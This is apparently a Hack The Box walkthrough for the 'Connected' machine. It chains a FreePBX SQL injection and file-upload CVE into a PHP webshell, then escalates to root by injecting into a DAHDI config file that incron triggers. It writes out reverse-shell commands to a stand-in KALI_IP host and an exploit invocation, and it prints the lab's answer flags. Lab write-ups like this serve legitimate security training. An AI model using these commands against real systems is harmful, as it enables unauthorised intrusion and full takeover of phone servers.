# Connected — Hack The Box

**OS:** Linux (CentOS/RHEL-based)  
**Difficulty:** Easy  
**IP:** 10.129.X.X  

---

## Summary

Connected is an Easy Linux machine running **FreePBX**, an open-source web interface for managing Asterisk-based phone systems. The attack chain exploits two chained CVEs: **CVE-2025-57819** (unauthenticated SQL Injection in FreePBX Endpoint Manager) to create an admin account, then **CVE-2025-61678** (authenticated arbitrary file upload) to drop a PHP webshell. After gaining a shell as the `asterisk` user, privilege escalation leverages an **incron + DAHDI** chain: incron watches for file creation events and triggers a DAHDI restart script that runs as root. The DAHDI init script sources a configuration file owned by the `asterisk` user, allowing injection of a reverse shell command that executes as root.

---

## Attack Chain

```
Nmap Scan → SSH (22), HTTP (80), HTTPS (443)
  → /etc/hosts: connected.htb
    → FreePBX identified on HTTP
      → CVE-2025-57819: SQLi in Endpoint Manager → create admin account
        → CVE-2025-61678: File upload → PHP webshell
          → Reverse shell as asterisk → user flag
            → incron watches dahdi_restart file
              → sysadmin_dahdi_restart runs as root
                → DAHDI sources /etc/dahdi/init.conf (owned by asterisk)
                  → Write reverse shell to init.conf → touch dahdi_restart → root
```

---

## Enumeration

### Port Scan

```bash
nmap -sC -sV -Pn 10.129.X.X
```

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH |
| 80 | HTTP | Apache (FreePBX) |
| 443 | HTTPS | Apache (FreePBX) |

### Virtual Host Setup

```bash
echo "10.129.X.X connected.htb" | sudo tee -a /etc/hosts
```

Browsing to `http://connected.htb` reveals a FreePBX login page. The footer or page source typically shows the version.

### Understanding FreePBX

FreePBX is a web-based open-source GUI for managing Asterisk, the most widely-used open-source PBX (Private Branch Exchange) system. It is commonly found in corporate environments and VoIP deployments. The **Endpoint Manager** module handles provisioning of IP phones and is where both CVEs reside.

---

## Step 1 — Exploitation (CVE-2025-57819 + CVE-2025-61678)

A combined exploit chains both vulnerabilities:

```bash
git clone https://github.com/0xEhab/FreePBX-CVE-2025-57819-RCE
cd FreePBX-CVE-2025-57819-RCE
python3 e.py -t connected.htb
```

### What the exploit does:

1. **CVE-2025-57819 — Unauthenticated SQL Injection** in the Endpoint Manager module. The exploit injects SQL to create a new admin account in the FreePBX database without any authentication
2. **CVE-2025-61678 — Authenticated Arbitrary File Upload** in the Endpoint Manager. Using the newly created admin account, the exploit uploads a PHP webshell to the web root
3. The webshell is accessible at `http://connected.htb/webshell.php?cmd=<command>`

### CVE Details

| CVE | Type | Auth Required | Impact |
|-----|------|--------------|--------|
| CVE-2025-57819 | SQL Injection | No | Create admin account, read/write database |
| CVE-2025-61678 | Arbitrary File Upload | Yes (admin) | Remote Code Execution via webshell |

---

## Step 2 — Reverse Shell

Start a listener on the attacker machine:

```bash
nc -lvnp 4444
```

Trigger the reverse shell through the webshell:

```bash
curl -L "http://connected.htb/webshell.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/KALI_IP/4444+0>%261'"
```

Shell received as `asterisk` user.

---

## Step 3 — User Flag

```bash
cat /home/asterisk/user.txt
# a055b68f753c382b7748cd328925fba6
```

---

## Step 4 — Privilege Escalation (incron + DAHDI Chain)

### Discovery

Enumerate the system for escalation paths:

```bash
# Check incron tables (filesystem event watcher)
cat /var/spool/incron/*

# Or check incrontab
incrontab -l
```

The incron configuration reveals:
```
/var/spool/asterisk/sysadmin/dahdi_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_dahdi_restart
```

This means: when the file `dahdi_restart` is written to (or created), incron automatically executes `/usr/sbin/sysadmin_dahdi_restart` **as root**.

### Understanding the Chain

**incron** is like cron, but triggered by filesystem events instead of time schedules. It watches files/directories using inotify and executes commands when events occur (file creation, modification, deletion, etc.).

**DAHDI** (Digium Asterisk Hardware Device Interface) is a kernel module framework for telephony hardware. Its restart script sources configuration from `/etc/dahdi/init.conf`.

The escalation chain:

```
1. touch dahdi_restart → triggers incron
2. incron runs sysadmin_dahdi_restart as root
3. sysadmin_dahdi_restart calls: /etc/init.d/dahdi restart
4. dahdi restart script: source /etc/dahdi/init.conf (runs as sh script)
5. /etc/dahdi/init.conf is OWNED BY asterisk (writable!)
```

### Exploitation

**On Kali — start a listener:**
```bash
nc -lvnp 5555
```

**On the target — write a reverse shell into init.conf:**
```bash
php -r 'file_put_contents("/etc/dahdi/init.conf", "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc KALI_IP 5555 >/tmp/f\n");'
```

**Trigger the incron event:**
```bash
touch /var/spool/asterisk/sysadmin/dahdi_restart
```

Root shell received on port 5555.

### Why the mkfifo Reverse Shell

The standard bash reverse shell (`bash -i >& /dev/tcp/...`) requires bash. The DAHDI init script runs under `/bin/sh`, which on CentOS/RHEL may be a dash or other minimal shell that does not support `/dev/tcp`. The **mkfifo** technique works with any POSIX shell:

```bash
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc KALI_IP 5555 >/tmp/f
```

It creates a named pipe (`/tmp/f`) and uses it to redirect I/O between `sh` and `nc`.

---

## Step 5 — Root Flag

```bash
cat /root/root.txt
# 5ef7d9fc6f8a7e1a6ff784f82db306b7
```

---

## Flags

| Flag | Value | Method |
|------|-------|--------|
| user.txt | a055b68f753c382b7748cd328925fba6 | FreePBX SQLi + File Upload → webshell → reverse shell |
| root.txt | 5ef7d9fc6f8a7e1a6ff784f82db306b7 | incron + DAHDI init.conf injection → root shell |

---

## Key Takeaways

- **CVE Chaining** — Individually, a SQLi and a file upload might seem moderate. Chained together (SQLi → admin account → file upload → RCE), they give full remote code execution without any initial credentials. Always look for ways to chain vulnerabilities
- **FreePBX / Asterisk** — VoIP systems like FreePBX are common in enterprise networks and often run with high privileges. The `asterisk` user frequently has access to telephony configuration that can be leveraged for escalation
- **incron — Filesystem Event Triggers** — Unlike cron (time-based), incron watches for file events using inotify. Check `/var/spool/incron/` and `incrontab -l` during enumeration. If a watched event triggers a privileged script, and you can control part of that script's execution, you have an escalation path
- **Source File Injection** — When a privileged script uses `source` (or `.`) to load a configuration file, and that file is writable by a lower-privileged user, you can inject arbitrary commands. This is a common pattern in Unix init scripts
- **mkfifo Reverse Shell** — When `/dev/tcp` is unavailable (non-bash shell), use the `mkfifo` + `nc` technique. It works with any POSIX shell and is more portable than bash-specific redirections
- **File Ownership Matters** — The entire escalation was possible because `/etc/dahdi/init.conf` was owned by the `asterisk` user instead of root. Always check file ownership on configuration files referenced by privileged processes
